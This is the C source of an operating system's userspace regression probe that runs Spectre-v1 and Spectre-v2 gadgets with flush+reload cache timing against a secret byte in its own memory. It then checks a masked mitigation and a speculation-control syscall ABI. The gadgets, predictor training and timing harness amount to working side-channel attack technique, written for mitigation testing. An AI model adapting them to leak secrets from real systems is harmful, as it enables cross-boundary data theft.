#include <stdbool.h>
#include <stddef.h>
#include <stdint.h>

#include <app.h>
#include <userlib.h>

#include <uapi/specprobe.h>

/*
 * M41 exploit-regression probe.
 *
 * The kernel starts this program once per mode and passes the mode in argv[0]
 * ("specprobe:control", "specprobe:v1", "specprobe:v2",
 * "specprobe:contract" or "specprobe:contract:<requested-trials>"). Every
 * mode writes a fixed uapi_specprobe_result record to a root-tmpfs file and
 * exits with UAPI_SPECPROBE_EXIT_OK unless its own model or I/O contract
 * fails.
 *
 * Nothing here touches a kernel address or a kernel secret. The victim
 * window, the secret byte, and the side-channel buffer all live in this
 * process's address space. The probe demonstrates whether the timing harness
 * can observe a userspace cache effect and whether the two Spectre-v1 gadget
 * shapes behave as expected; it is not a kernel attack.
 */

#define SPECPROBE_CALIBRATION_LINES  64u
#define SPECPROBE_CALIBRATION_STRIDE 4u
#define SPECPROBE_CONTROL_ROUNDS     32u
/*
 * 128 randomized in-bounds calls keep the conditional branch predicted
 * not-taken through the attack. Shorter or strictly sequential training lets
 * the predictor learn the one-taken-per-round pattern and suppresses the
 * misprediction this probe is meant to measure.
 */
#define SPECPROBE_TRAIN_CALLS        128u
#define SPECPROBE_CONTRACT_ROUNDS    8u

#define SPECPROBE_STRIDE UAPI_SPECPROBE_SIDE_STRIDE
#define SPECPROBE_LINES  UAPI_SPECPROBE_SIDE_LINES

/* One page: the first 256 bytes are the in-bounds window, 0x800 is the secret. */
static uint8_t specprobe_victim[SPECPROBE_STRIDE]
    __attribute__((aligned(4096)));
static volatile uint8_t specprobe_side[UAPI_SPECPROBE_SIDE_SIZE]
    __attribute__((aligned(4096)));
static volatile uint8_t specprobe_sink;
static volatile size_t specprobe_attack_index;
static volatile size_t specprobe_train_index;
/*
 * The checked gadget compares against a memory operand that the harness
 * flushes before the attack. The resulting cache miss keeps the branch
 * unresolved long enough for the out-of-bounds load to issue speculatively.
 */
static volatile uint32_t specprobe_window_size = UAPI_SPECPROBE_WINDOW_SIZE;

typedef void (*specprobe_v2_fn)(size_t);
static specprobe_v2_fn volatile specprobe_v2_branch;

struct specprobe_clock {
    uint64_t hit;
    uint64_t miss;
    uint64_t threshold;
    bool distinguishable;
    bool available;
};

static const char *const specprobe_mode_names[] = {
    NULL,
    "control",
    "v1",
    "v2",
    "contract",
    "spec",
};

static const char *const specprobe_mode_paths[] = {
    NULL,
    "/specprobe-control",
    "/specprobe-v1",
    "/specprobe-v2",
    "/specprobe-contract",
    "/specprobe-spec",
};

static uint32_t specprobe_vendor(void)
{
    uint32_t eax;
    uint32_t ebx;
    uint32_t ecx;
    uint32_t edx;

    __asm__ volatile("cpuid"
                     : "=a"(eax), "=b"(ebx), "=c"(ecx), "=d"(edx)
                     : "a"(1u), "c"(0u));
    if ((ecx & (1u << 31)) == 0u) {
        return UAPI_SPECPROBE_VENDOR_NONE;
    }

    __asm__ volatile("cpuid"
                     : "=a"(eax), "=b"(ebx), "=c"(ecx), "=d"(edx)
                     : "a"(0x40000000u), "c"(0u));
    /*
     * QEMU reports "KVMKVMKVM" and "TCGTCGTCG" as nine-byte signatures and
     * pads the last four-byte word with zeros, so only the first byte of EDX
     * is part of the vendor name.
     */
    if (ebx == 0x4b4d564bu && ecx == 0x564b4d56u &&
        (uint8_t)edx == (uint8_t)'M') {
        return UAPI_SPECPROBE_VENDOR_KVM;
    }
    if (ebx == 0x54474354u && ecx == 0x43544743u &&
        (uint8_t)edx == (uint8_t)'G') {
        return UAPI_SPECPROBE_VENDOR_TCG;
    }
    return UAPI_SPECPROBE_VENDOR_OTHER;
}

static bool specprobe_has_tsc(void)
{
    uint32_t eax;
    uint32_t ebx;
    uint32_t ecx;
    uint32_t edx;

    __asm__ volatile("cpuid"
                     : "=a"(eax), "=b"(ebx), "=c"(ecx), "=d"(edx)
                     : "a"(1u), "c"(0u));
    (void)eax;
    (void)ebx;
    (void)ecx;
    return (edx & (1u << 4)) != 0u;
}

static bool specprobe_has_clflush(void)
{
    uint32_t eax;
    uint32_t ebx;
    uint32_t ecx;
    uint32_t edx;

    __asm__ volatile("cpuid"
                     : "=a"(eax), "=b"(ebx), "=c"(ecx), "=d"(edx)
                     : "a"(1u), "c"(0u));
    (void)eax;
    (void)ebx;
    (void)ecx;
    return (edx & (1u << 19)) != 0u;
}

static inline uint64_t specprobe_rdtsc(void)
{
    uint32_t low;
    uint32_t high;

    __asm__ volatile("rdtsc" : "=a"(low), "=d"(high));
    return ((uint64_t)high << 32) | (uint64_t)low;
}

static inline void specprobe_lfence(void)
{
    __asm__ volatile("lfence" ::: "memory");
}

static inline void specprobe_mfence(void)
{
    __asm__ volatile("mfence" ::: "memory");
}

static inline void specprobe_clflush(volatile const void *address)
{
    __asm__ volatile("clflush (%0)" : : "r"(address) : "memory");
}

static inline uint64_t specprobe_time_read(volatile const uint8_t *address)
{
    uint64_t start;
    uint64_t end;

    specprobe_lfence();
    start = specprobe_rdtsc();
    (void)*address;
    specprobe_lfence();
    end = specprobe_rdtsc();
    return end - start;
}

static uint64_t specprobe_median(uint64_t *values, uint32_t count)
{
    for (uint32_t i = 1; i < count; i++) {
        uint64_t value = values[i];
        uint32_t j = i;

        while (j > 0u && values[j - 1u] > value) {
            values[j] = values[j - 1u];
            j--;
        }
        values[j] = value;
    }
    return values[count / 2u];
}

#define SPECPROBE_SETTLE_LINES 2u

/*
 * Dirty one byte in every side-channel page before calibrating. An untouched
 * BSS range can be backed by a single shared zero page, which makes unrelated
 * 4K-strided lines alias one physical cache line and turns the mask check into
 * a false positive. A private page per line keeps the model honest.
 */
static void specprobe_init_side(void)
{
    for (uint32_t i = 0; i < SPECPROBE_LINES; i++) {
        specprobe_side[(size_t)i * SPECPROBE_STRIDE] = 0u;
    }
    specprobe_mfence();
}

/*
 * Flush only the line a successful leak would touch, plus a couple of cold
 * lines used to give the speculative fill time to land. Flushing and then
 * scanning every 4K-strided line would let the scan itself warm the target
 * line (next-page prefetch and L1 set pressure), which turns the masked model
 * into a false positive on some hosts.
 */
static void specprobe_flush_secret(void)
{
    specprobe_clflush(&specprobe_side[(size_t)UAPI_SPECPROBE_SECRET_VALUE *
                                     SPECPROBE_STRIDE]);
    for (uint32_t i = 1; i <= SPECPROBE_SETTLE_LINES; i++) {
        specprobe_clflush(&specprobe_side[(size_t)i * SPECPROBE_STRIDE]);
    }
    specprobe_mfence();
}

static void specprobe_flush_size(void)
{
    specprobe_clflush((const volatile void *)&specprobe_window_size);
    specprobe_mfence();
}

static void specprobe_settle(void)
{
    for (uint32_t i = 1; i <= SPECPROBE_SETTLE_LINES; i++) {
        (void)specprobe_side[(size_t)i * SPECPROBE_STRIDE];
    }
    specprobe_lfence();
}

static uint64_t specprobe_measure_secret(const struct specprobe_clock *clock,
                                         uint32_t *recovered)
{
    uint64_t secret_time;

    specprobe_settle();
    secret_time = specprobe_time_read(
        &specprobe_side[(size_t)UAPI_SPECPROBE_SECRET_VALUE *
                        SPECPROBE_STRIDE]);
    if (secret_time <= clock->threshold) {
        *recovered = UAPI_SPECPROBE_SECRET_VALUE;
    }
    return secret_time;
}

static struct specprobe_clock specprobe_calibrate(void)
{
    uint64_t cold[SPECPROBE_CALIBRATION_LINES];
    uint64_t warm[SPECPROBE_CALIBRATION_LINES];
    struct specprobe_clock clock;

    clock.hit = 0u;
    clock.miss = 0u;
    clock.threshold = 0u;
    clock.distinguishable = false;
    clock.available = specprobe_has_tsc() && specprobe_has_clflush();
    if (!clock.available) {
        return clock;
    }

    for (uint32_t i = 0; i < SPECPROBE_CALIBRATION_LINES; i++) {
        volatile const uint8_t *line =
            &specprobe_side[(size_t)i * SPECPROBE_CALIBRATION_STRIDE *
                            SPECPROBE_STRIDE];

        specprobe_clflush(line);
        specprobe_mfence();
        cold[i] = specprobe_time_read(line);
        warm[i] = specprobe_time_read(line);
    }

    clock.miss = specprobe_median(cold, SPECPROBE_CALIBRATION_LINES);
    clock.hit = specprobe_median(warm, SPECPROBE_CALIBRATION_LINES);
    if (clock.miss > clock.hit + UAPI_SPECPROBE_MIN_DELTA) {
        clock.distinguishable = true;
        clock.threshold = clock.hit + (clock.miss - clock.hit) / 2u;
    }
    return clock;
}

static size_t specprobe_mask(size_t index)
{
    size_t mask =
        (size_t)0 - (size_t)(index < specprobe_window_size);

    return index & mask;
}

/*
 * Warm the out-of-window secret line architecturally before each attack so
 * the speculative load only has to wait for the dependent side-channel miss,
 * not for a cold victim miss as well. The volatile read keeps GCC from
 * deleting the prime as dead code.
 */
static void specprobe_prime_secret(void)
{
    volatile const uint8_t *secret =
        (volatile const uint8_t *)&specprobe_victim[
            UAPI_SPECPROBE_SECRET_OFFSET];

    (void)*secret;
    specprobe_mfence();
}

/*
 * The conditional branch in this gadget leaks or stays silent depending on
 * where the branch lands in the BTB on this microarchitecture. Examine the
 * same gadget at several page-aligned addresses; a round counts as a leak
 * when any placement produces the side-channel fill. The branchless masked
 * model below has no such address sensitivity.
 */
#define SPECPROBE_V1_COPIES 8u

#define SPECPROBE_DEFINE_UNMASKED(name)                                      \
    __attribute__((noinline, noclone, aligned(4096)))                        \
    static void name(size_t index)                                           \
    {                                                                        \
        if (index < specprobe_window_size) {                                 \
            uint8_t value = specprobe_victim[index];                         \
                                                                             \
            specprobe_sink =                                                 \
                specprobe_side[(size_t)value * SPECPROBE_STRIDE];            \
        }                                                                    \
    }

SPECPROBE_DEFINE_UNMASKED(specprobe_victim_unmasked0)
SPECPROBE_DEFINE_UNMASKED(specprobe_victim_unmasked1)
SPECPROBE_DEFINE_UNMASKED(specprobe_victim_unmasked2)
SPECPROBE_DEFINE_UNMASKED(specprobe_victim_unmasked3)
SPECPROBE_DEFINE_UNMASKED(specprobe_victim_unmasked4)
SPECPROBE_DEFINE_UNMASKED(specprobe_victim_unmasked5)
SPECPROBE_DEFINE_UNMASKED(specprobe_victim_unmasked6)
SPECPROBE_DEFINE_UNMASKED(specprobe_victim_unmasked7)

typedef void (*specprobe_victim_fn)(size_t);

static specprobe_victim_fn const
    specprobe_unmasked_copies[SPECPROBE_V1_COPIES] = {
        specprobe_victim_unmasked0,
        specprobe_victim_unmasked1,
        specprobe_victim_unmasked2,
        specprobe_victim_unmasked3,
        specprobe_victim_unmasked4,
        specprobe_victim_unmasked5,
        specprobe_victim_unmasked6,
        specprobe_victim_unmasked7,
    };

__attribute__((noinline, noclone))
static void specprobe_victim_masked(size_t index)
{
    uint8_t value = specprobe_victim[specprobe_mask(index)];

    specprobe_sink = specprobe_side[(size_t)value * SPECPROBE_STRIDE];
}

__attribute__((noinline, noclone))
static void specprobe_v2_gadget(size_t index)
{
    uint8_t value = specprobe_victim[index];

    specprobe_sink = specprobe_side[(size_t)value * SPECPROBE_STRIDE];
}

__attribute__((noinline, noclone))
static void specprobe_v2_safe(size_t index)
{
    (void)index;
    specprobe_sink = specprobe_victim[0u];
}

__attribute__((noinline, noclone))
static void specprobe_v2_invoke(size_t index)
{
    specprobe_v2_branch(index);
}

static uint32_t specprobe_rng_state = 0x9E3779B9u;

static uint32_t specprobe_training_index(void)
{
    uint32_t value = specprobe_rng_state;

    value ^= value << 13;
    value ^= value >> 17;
    value ^= value << 5;
    specprobe_rng_state = value;
    return value % UAPI_SPECPROBE_WINDOW_SIZE;
}

static void specprobe_train_unmasked(specprobe_victim_fn victim)
{
    for (uint32_t i = 0; i < SPECPROBE_TRAIN_CALLS; i++) {
        specprobe_train_index = (size_t)specprobe_training_index();
        victim(specprobe_train_index);
    }
}

static void specprobe_train_masked(void)
{
    for (uint32_t i = 0; i < SPECPROBE_TRAIN_CALLS; i++) {
        specprobe_train_index = (size_t)specprobe_training_index();
        specprobe_victim_masked(specprobe_train_index);
    }
}

static uint32_t specprobe_run_unmasked(const struct specprobe_clock *clock,
                                       uint32_t rounds, uint32_t *recovered)
{
    uint32_t hits = 0u;

    *recovered = UINT32_MAX;
    for (uint32_t round = 0; round < rounds; round++) {
        bool leaked = false;

        for (uint32_t copy = 0; copy < SPECPROBE_V1_COPIES; copy++) {
            specprobe_flush_secret();
            specprobe_train_unmasked(specprobe_unmasked_copies[copy]);
            specprobe_flush_size();
            specprobe_prime_secret();
            specprobe_attack_index = UAPI_SPECPROBE_SECRET_OFFSET;
            specprobe_unmasked_copies[copy](specprobe_attack_index);
            if (specprobe_measure_secret(clock, recovered) <=
                clock->threshold) {
                leaked = true;
            }
        }
        if (leaked) {
            hits++;
        }
    }
    return hits;
}

static uint32_t specprobe_run_masked(const struct specprobe_clock *clock,
                                     uint32_t rounds, uint32_t *recovered)
{
    uint32_t hits = 0u;

    *recovered = UINT32_MAX;
    for (uint32_t round = 0; round < rounds; round++) {
        specprobe_flush_secret();
        specprobe_train_masked();
        specprobe_flush_size();
        specprobe_prime_secret();
        specprobe_attack_index = UAPI_SPECPROBE_SECRET_OFFSET;
        specprobe_victim_masked(specprobe_attack_index);
        if (specprobe_measure_secret(clock, recovered) <= clock->threshold) {
            hits++;
        }
    }
    return hits;
}

static uint32_t specprobe_run_v2(const struct specprobe_clock *clock,
                                 uint32_t rounds, uint32_t *recovered)
{
    uint32_t hits = 0u;

    *recovered = UINT32_MAX;
    for (uint32_t round = 0; round < rounds; round++) {
        specprobe_flush_secret();
        specprobe_v2_branch = specprobe_v2_gadget;
        for (uint32_t i = 0; i < SPECPROBE_TRAIN_CALLS; i++) {
            specprobe_train_index = (size_t)specprobe_training_index();
            specprobe_v2_invoke(specprobe_train_index);
        }
        specprobe_prime_secret();
        specprobe_v2_branch = specprobe_v2_safe;
        specprobe_attack_index = UAPI_SPECPROBE_SECRET_OFFSET;
        specprobe_v2_invoke(specprobe_attack_index);
        if (specprobe_measure_secret(clock, recovered) <= clock->threshold) {
            hits++;
        }
    }
    return hits;
}

static uint32_t specprobe_control_rounds(const struct specprobe_clock *clock,
                                         uint32_t rounds, uint32_t *recovered)
{
    uint32_t hits = 0u;

    *recovered = UINT32_MAX;
    for (uint32_t round = 0; round < rounds; round++) {
        specprobe_flush_secret();
        /*
         * Positive control: touch the known line architecturally. If the
         * harness cannot see this, it cannot be trusted to interpret a
         * speculative result either.
         */
        specprobe_sink =
            specprobe_side[(size_t)UAPI_SPECPROBE_SECRET_VALUE *
                           SPECPROBE_STRIDE];
        specprobe_mfence();
        if (specprobe_measure_secret(clock, recovered) <= clock->threshold) {
            hits++;
        }
    }
    return hits;
}

static bool specprobe_model_ok(void)
{
    return specprobe_mask(UAPI_SPECPROBE_SECRET_OFFSET) == 0u &&
           specprobe_mask(0u) == 0u &&
           specprobe_mask(UAPI_SPECPROBE_WINDOW_SIZE - 1u) ==
               UAPI_SPECPROBE_WINDOW_SIZE - 1u &&
           specprobe_mask(UAPI_SPECPROBE_WINDOW_SIZE) == 0u;
}

static bool specprobe_parse_decimal(const char *text, uint32_t *value)
{
    uint64_t result = 0u;
    bool any = false;

    if (text == NULL || *text == '\0') {
        return false;
    }
    while (*text != '\0') {
        uint32_t digit;

        if (*text < '0' || *text > '9') {
            return false;
        }
        digit = (uint32_t)(*text - '0');
        if (result > (0xFFFFFFFFull - (uint64_t)digit) / 10ull) {
            result = 0xFFFFFFFFull;
        } else {
            result = result * 10ull + (uint64_t)digit;
        }
        any = true;
        text++;
    }
    *value = (uint32_t)result;
    return any;
}

static bool specprobe_prefix(const char *text, const char *prefix)
{
    while (*prefix != '\0') {
        if (*text != *prefix) {
            return false;
        }
        text++;
        prefix++;
    }
    return true;
}

static uint32_t specprobe_parse_mode(const char *argument,
                                     const char **suffix)
{
    const char *token;
    const char *end;
    uint32_t mode;

    *suffix = NULL;
    if (argument == NULL || !specprobe_prefix(argument, "specprobe:")) {
        return 0u;
    }
    token = argument + 10;
    end = token;
    while (*end != '\0' && *end != ':') {
        end++;
    }
    if (*end == ':') {
        *suffix = end + 1;
    }
    for (mode = UAPI_SPECPROBE_MODE_CONTROL;
         mode <= UAPI_SPECPROBE_MODE_SPEC; mode++) {
        const char *name = specprobe_mode_names[mode];
        const char *text = token;
        const char *expected = name;

        while (text < end && *expected != '\0' && *text == *expected) {
            text++;
            expected++;
        }
        if (text == end && *expected == '\0') {
            return mode;
        }
    }
    return 0u;
}

static int specprobe_write_result(const char *path,
                                  struct uapi_specprobe_result *result)
{
    long fd;
    long written;

    result->checksum = uapi_specprobe_checksum(result);
    fd = user_open(path, UAPI_O_CREAT | UAPI_O_WRONLY | UAPI_O_TRUNC, 0644);
    if (fd < 0) {
        return UAPI_SPECPROBE_EXIT_IO;
    }
    written = user_write(fd, result, sizeof(*result));
    if (user_close(fd) != 0) {
        return UAPI_SPECPROBE_EXIT_IO;
    }
    if (written != (long)sizeof(*result)) {
        return UAPI_SPECPROBE_EXIT_IO;
    }
    return UAPI_SPECPROBE_EXIT_OK;
}

static int specprobe_spec_fail(struct uapi_specprobe_result *result,
                               uint32_t reason)
{
    result->verdict = UAPI_SPECPROBE_VERDICT_ERROR;
    result->reason = reason;
    return UAPI_SPECPROBE_EXIT_INTERNAL;
}

/*
 * M42 ring-3 ABI exercise. This mode never looks at a kernel address: it
 * asks the kernel for the versioned status struct, changes only its own
 * policy, confirms fork inheritance, and checks the privilege/lockdown gates.
 */
static int specprobe_run_spec(struct uapi_specprobe_result *result)
{
    struct uapi_spec_info info;
    uint32_t checks = 0u;
    long child;
    long rc;
    int status = -1;

    if (user_spec_info(&info) != 0) {
        return specprobe_spec_fail(result, UAPI_SPECPROBE_REASON_SPEC_INFO);
    }
    result->trials = UAPI_SPEC_INFO_VERSION;
    result->secret = info.magic;
    result->leak_hits = info.abi_max;
    result->leak_trials = info.size;
    result->masked_hits = info.features;
    result->masked_trials = info.vulnerabilities;
    result->reserved = info.controls;
    result->hit_cycles = info.spec_ctrl;
    result->miss_cycles = info.spec_ctrl_writes;
    result->threshold = info.ssbd_writes;
    result->target = (uint64_t)(uintptr_t)&info;
    result->unmasked_index = info.policy;
    if (info.magic != UAPI_SPEC_INFO_MAGIC ||
        info.version != UAPI_SPEC_INFO_VERSION ||
        info.size != sizeof(info) ||
        info.abi_max != UAPI_SYSCALL_MAX ||
        info.policy != UAPI_SPEC_SSBD_AUTO) {
        return specprobe_spec_fail(result, UAPI_SPECPROBE_REASON_SPEC_INFO);
    }
    checks++;

    rc = user_spec_control(UAPI_SPEC_SSBD_ON);
    if (rc != UAPI_SPEC_SSBD_ON) {
        return specprobe_spec_fail(result,
                                   UAPI_SPECPROBE_REASON_SPEC_CONTROL);
    }
    checks++;
    if (user_spec_info(&info) != 0 ||
        info.policy != UAPI_SPEC_SSBD_ON) {
        return specprobe_spec_fail(result,
                                   UAPI_SPECPROBE_REASON_SPEC_CONTROL);
    }
    result->masked_index = info.policy;
    checks++;

    /* A child must inherit the parent's policy across fork. */
    child = user_fork();
    if (child == 0) {
        struct uapi_spec_info child_info;

        if (user_spec_info(&child_info) != 0) {
            user_exit(1);
        }
        user_exit(child_info.policy == UAPI_SPEC_SSBD_ON ? 0 : 1);
    }
    if (child < 0 ||
        user_waitpid(child, &status, 0) != child || status != 0) {
        return specprobe_spec_fail(result,
                                   UAPI_SPECPROBE_REASON_SPEC_INHERIT);
    }
    checks++;

    /* A policy value wider than 32 bits must not alias AUTO by truncation. */
    rc = user_syscall6(UAPI_SYS_SPEC_CONTROL, 0x100000000ll, 0, 0, 0, 0, 0);
    if (rc != -UAPI_EINVAL) {
        return specprobe_spec_fail(result,
                                   UAPI_SPECPROBE_REASON_SPEC_CONTROL);
    }
    checks++;

    /*
     * Root may request OFF when lockdown is not confidentiality; under a
     * stricter live policy the same request must be denied and the stored
     * ON policy must survive.
     */
    rc = user_spec_control(UAPI_SPEC_SSBD_OFF);
    if (rc == UAPI_SPEC_SSBD_OFF) {
        checks++;
        if (user_spec_info(&info) != 0 ||
            info.policy != UAPI_SPEC_SSBD_OFF) {
            return specprobe_spec_fail(
                result, UAPI_SPECPROBE_REASON_SPEC_CONTROL);
        }
        checks++;
    } else if (rc == -UAPI_EPERM) {
        result->reserved |= UAPI_SPECPROBE_SPEC_FLAG_OFF_DENIED;
        checks++;
        if (user_spec_info(&info) != 0 ||
            info.policy != UAPI_SPEC_SSBD_ON) {
            return specprobe_spec_fail(
                result, UAPI_SPECPROBE_REASON_SPEC_CONTROL);
        }
        checks++;
    } else {
        return specprobe_spec_fail(result,
                                   UAPI_SPECPROBE_REASON_SPEC_CONTROL);
    }
    if (user_spec_control(UAPI_SPEC_SSBD_AUTO) != UAPI_SPEC_SSBD_AUTO) {
        return specprobe_spec_fail(result,
                                   UAPI_SPECPROBE_REASON_SPEC_CONTROL);
    }
    checks++;

    /*
     * A non-root process may still request ON/AUTO but never OFF. Run it in a
     * child so the parent stays root and can write the result record to the
     * root-owned tmpfs.
     */
    child = user_fork();
    if (child == 0) {
        if (user_setuid(1000u) != 0 || user_getuid() != 1000) {
            user_exit(2);
        }
        if (user_spec_control(UAPI_SPEC_SSBD_OFF) != -UAPI_EPERM) {
            user_exit(3);
        }
        if (user_spec_control(UAPI_SPEC_SSBD_ON) != UAPI_SPEC_SSBD_ON) {
            user_exit(4);
        }
        if (user_spec_control(UAPI_SPEC_SSBD_AUTO) != UAPI_SPEC_SSBD_AUTO) {
            user_exit(5);
        }
        user_exit(0);
    }
    if (child < 0 ||
        user_waitpid(child, &status, 0) != child || status != 0) {
        return specprobe_spec_fail(result,
                                   UAPI_SPECPROBE_REASON_SPEC_CONTROL);
    }
    checks++;
    if (user_spec_info(&info) != 0 ||
        info.policy != UAPI_SPEC_SSBD_AUTO) {
        return specprobe_spec_fail(result, UAPI_SPECPROBE_REASON_SPEC_INFO);
    }
    result->recovered = info.policy;
    checks++;

    result->completed = checks;
    result->verdict = UAPI_SPECPROBE_VERDICT_OK;
    result->reason = UAPI_SPECPROBE_REASON_OK;
    return UAPI_SPECPROBE_EXIT_OK;
}

int user_main(long argc, char **argv)
{
    static struct uapi_specprobe_result result;
    struct specprobe_clock clock;
    const char *suffix = NULL;
    uint32_t mode;
    uint32_t requested = UAPI_SPECPROBE_DEFAULT_TRIALS;
    uint32_t recovered = UINT32_MAX;
    uint32_t hits = 0u;
    uint32_t rounds = 0u;

    if (argc < 1 || argv == NULL || argv[0] == NULL) {
        return UAPI_SPECPROBE_EXIT_USAGE;
    }
    mode = specprobe_parse_mode(argv[0], &suffix);
    if (mode == 0u) {
        return UAPI_SPECPROBE_EXIT_USAGE;
    }
    if (mode == UAPI_SPECPROBE_MODE_CONTRACT) {
        if (suffix != NULL && !specprobe_parse_decimal(suffix, &requested)) {
            return UAPI_SPECPROBE_EXIT_USAGE;
        }
    } else if (suffix != NULL && *suffix != '\0') {
        return UAPI_SPECPROBE_EXIT_USAGE;
    }

    specprobe_init_side();
    for (uint32_t i = 0; i < UAPI_SPECPROBE_WINDOW_SIZE; i++) {
        specprobe_victim[i] = 0u;
    }
    specprobe_victim[UAPI_SPECPROBE_SECRET_OFFSET] =
        UAPI_SPECPROBE_SECRET_VALUE;

    result.magic = UAPI_SPECPROBE_MAGIC;
    result.version = UAPI_SPECPROBE_VERSION;
    result.mode = (uint16_t)mode;
    result.pid = (uint32_t)user_getpid();
    result.trials = requested;
    result.completed = 0u;
    result.timing = UAPI_SPECPROBE_TIMING_NONE;
    result.vendor = specprobe_vendor();
    result.secret = UAPI_SPECPROBE_SECRET_VALUE;
    result.recovered = UINT32_MAX;
    result.leak_hits = 0u;
    result.leak_trials = 0u;
    result.masked_hits = 0u;
    result.masked_trials = 0u;
    result.verdict = UAPI_SPECPROBE_VERDICT_INCONCLUSIVE;
    result.reason = UAPI_SPECPROBE_REASON_OK;
    result.reserved = 0u;
    result.hit_cycles = 0u;
    result.miss_cycles = 0u;
    result.threshold = 0u;
    result.target = (uint64_t)(uintptr_t)&specprobe_side[0];
    result.target_size = UAPI_SPECPROBE_SIDE_SIZE;
    result.unmasked_index = UAPI_SPECPROBE_SECRET_OFFSET;
    result.masked_index =
        (uint64_t)specprobe_mask(UAPI_SPECPROBE_SECRET_OFFSET);
    result.checksum = 0u;

    if (mode == UAPI_SPECPROBE_MODE_SPEC) {
        int spec_status = specprobe_run_spec(&result);

        if (specprobe_write_result(specprobe_mode_paths[mode], &result) !=
            UAPI_SPECPROBE_EXIT_OK) {
            return UAPI_SPECPROBE_EXIT_IO;
        }
        return spec_status;
    }

    clock = specprobe_calibrate();
    result.hit_cycles = clock.hit;
    result.miss_cycles = clock.miss;
    result.threshold = clock.threshold;
    if (clock.available) {
        result.timing = UAPI_SPECPROBE_TIMING_TSC;
    }

    if (!clock.available) {
        result.verdict = UAPI_SPECPROBE_VERDICT_INCONCLUSIVE;
        result.reason = UAPI_SPECPROBE_REASON_NO_CLFLUSH;
    } else if (!specprobe_model_ok()) {
        result.verdict = UAPI_SPECPROBE_VERDICT_ERROR;
        result.reason = UAPI_SPECPROBE_REASON_MODEL;
    } else if (mode == UAPI_SPECPROBE_MODE_CONTRACT) {
        uint32_t trials = requested;

        if (trials < UAPI_SPECPROBE_MIN_TRIALS) {
            trials = UAPI_SPECPROBE_MIN_TRIALS;
        }
        if (trials > UAPI_SPECPROBE_MAX_TRIALS) {
            trials = UAPI_SPECPROBE_MAX_TRIALS;
        }
        result.completed = trials;
        if (!clock.distinguishable) {
            result.verdict = UAPI_SPECPROBE_VERDICT_INCONCLUSIVE;
            result.reason = UAPI_SPECPROBE_REASON_INDISTINGUISHABLE;
        } else {
            rounds = SPECPROBE_CONTRACT_ROUNDS;
            hits = specprobe_control_rounds(&clock, rounds, &recovered);
            result.leak_hits = hits;
            result.leak_trials = rounds;
            result.recovered = recovered;
            if (hits > 0u) {
                result.verdict = UAPI_SPECPROBE_VERDICT_LEAK;
            } else {
                result.verdict = UAPI_SPECPROBE_VERDICT_INCONCLUSIVE;
                result.reason = UAPI_SPECPROBE_REASON_NO_SIGNAL;
            }
        }
    } else if ((mode == UAPI_SPECPROBE_MODE_V1 ||
                mode == UAPI_SPECPROBE_MODE_V2) &&
               result.vendor == UAPI_SPECPROBE_VENDOR_TCG) {
        /*
         * TCG has no speculation model. Its timing split is an emulator
         * artifact, and clflush is not faithful enough to support the v2
         * model either. Refuse to report a leak or a mitigation from a cell
         * that cannot represent the behavior under test.
         */
        result.verdict = UAPI_SPECPROBE_VERDICT_INCONCLUSIVE;
        result.reason = UAPI_SPECPROBE_REASON_NO_SPECULATION;
    } else if (!clock.distinguishable) {
        result.verdict = UAPI_SPECPROBE_VERDICT_INCONCLUSIVE;
        result.reason = UAPI_SPECPROBE_REASON_INDISTINGUISHABLE;
    } else if (mode == UAPI_SPECPROBE_MODE_CONTROL) {
        rounds = SPECPROBE_CONTROL_ROUNDS;
        hits = specprobe_control_rounds(&clock, rounds, &recovered);
        result.completed = rounds;
        result.leak_hits = hits;
        result.leak_trials = rounds;
        result.recovered = recovered;
        if (hits * 2u >= rounds) {
            result.verdict = UAPI_SPECPROBE_VERDICT_LEAK;
        } else {
            result.verdict = UAPI_SPECPROBE_VERDICT_ERROR;
            result.reason = UAPI_SPECPROBE_REASON_NO_SIGNAL;
        }
    } else if (mode == UAPI_SPECPROBE_MODE_V1) {
        uint32_t unmasked_recovered;
        uint32_t masked_recovered;

        rounds = UAPI_SPECPROBE_DEFAULT_TRIALS;
        result.completed = rounds;
        hits = specprobe_run_unmasked(&clock, rounds, &unmasked_recovered);
        result.leak_hits = hits;
        result.leak_trials = rounds;
        result.recovered = unmasked_recovered;
        result.masked_trials = rounds;
        result.masked_hits =
            specprobe_run_masked(&clock, rounds, &masked_recovered);
        if (result.masked_hits > 0u) {
            result.verdict = UAPI_SPECPROBE_VERDICT_ERROR;
            result.reason = UAPI_SPECPROBE_REASON_MASK_LEAK;
        } else if (hits > 0u) {
            result.verdict = UAPI_SPECPROBE_VERDICT_LEAK;
            result.reason = UAPI_SPECPROBE_REASON_OK;
        } else {
            result.verdict = UAPI_SPECPROBE_VERDICT_INCONCLUSIVE;
            result.reason = UAPI_SPECPROBE_REASON_NO_SIGNAL;
        }
    } else if (mode == UAPI_SPECPROBE_MODE_V2) {
        rounds = UAPI_SPECPROBE_DEFAULT_TRIALS;
        result.completed = rounds;
        hits = specprobe_run_v2(&clock, rounds, &recovered);
        result.leak_hits = hits;
        result.leak_trials = rounds;
        result.recovered = recovered;
        if (hits > 0u) {
            result.verdict = UAPI_SPECPROBE_VERDICT_LEAK;
        } else {
            result.verdict = UAPI_SPECPROBE_VERDICT_INCONCLUSIVE;
            result.reason = UAPI_SPECPROBE_REASON_NO_SIGNAL;
        }
    } else {
        return UAPI_SPECPROBE_EXIT_USAGE;
    }

    if (specprobe_write_result(specprobe_mode_paths[mode], &result) !=
        UAPI_SPECPROBE_EXIT_OK) {
        return UAPI_SPECPROBE_EXIT_IO;
    }
    if (result.verdict == UAPI_SPECPROBE_VERDICT_ERROR) {
        return UAPI_SPECPROBE_EXIT_INTERNAL;
    }
    return UAPI_SPECPROBE_EXIT_OK;
}
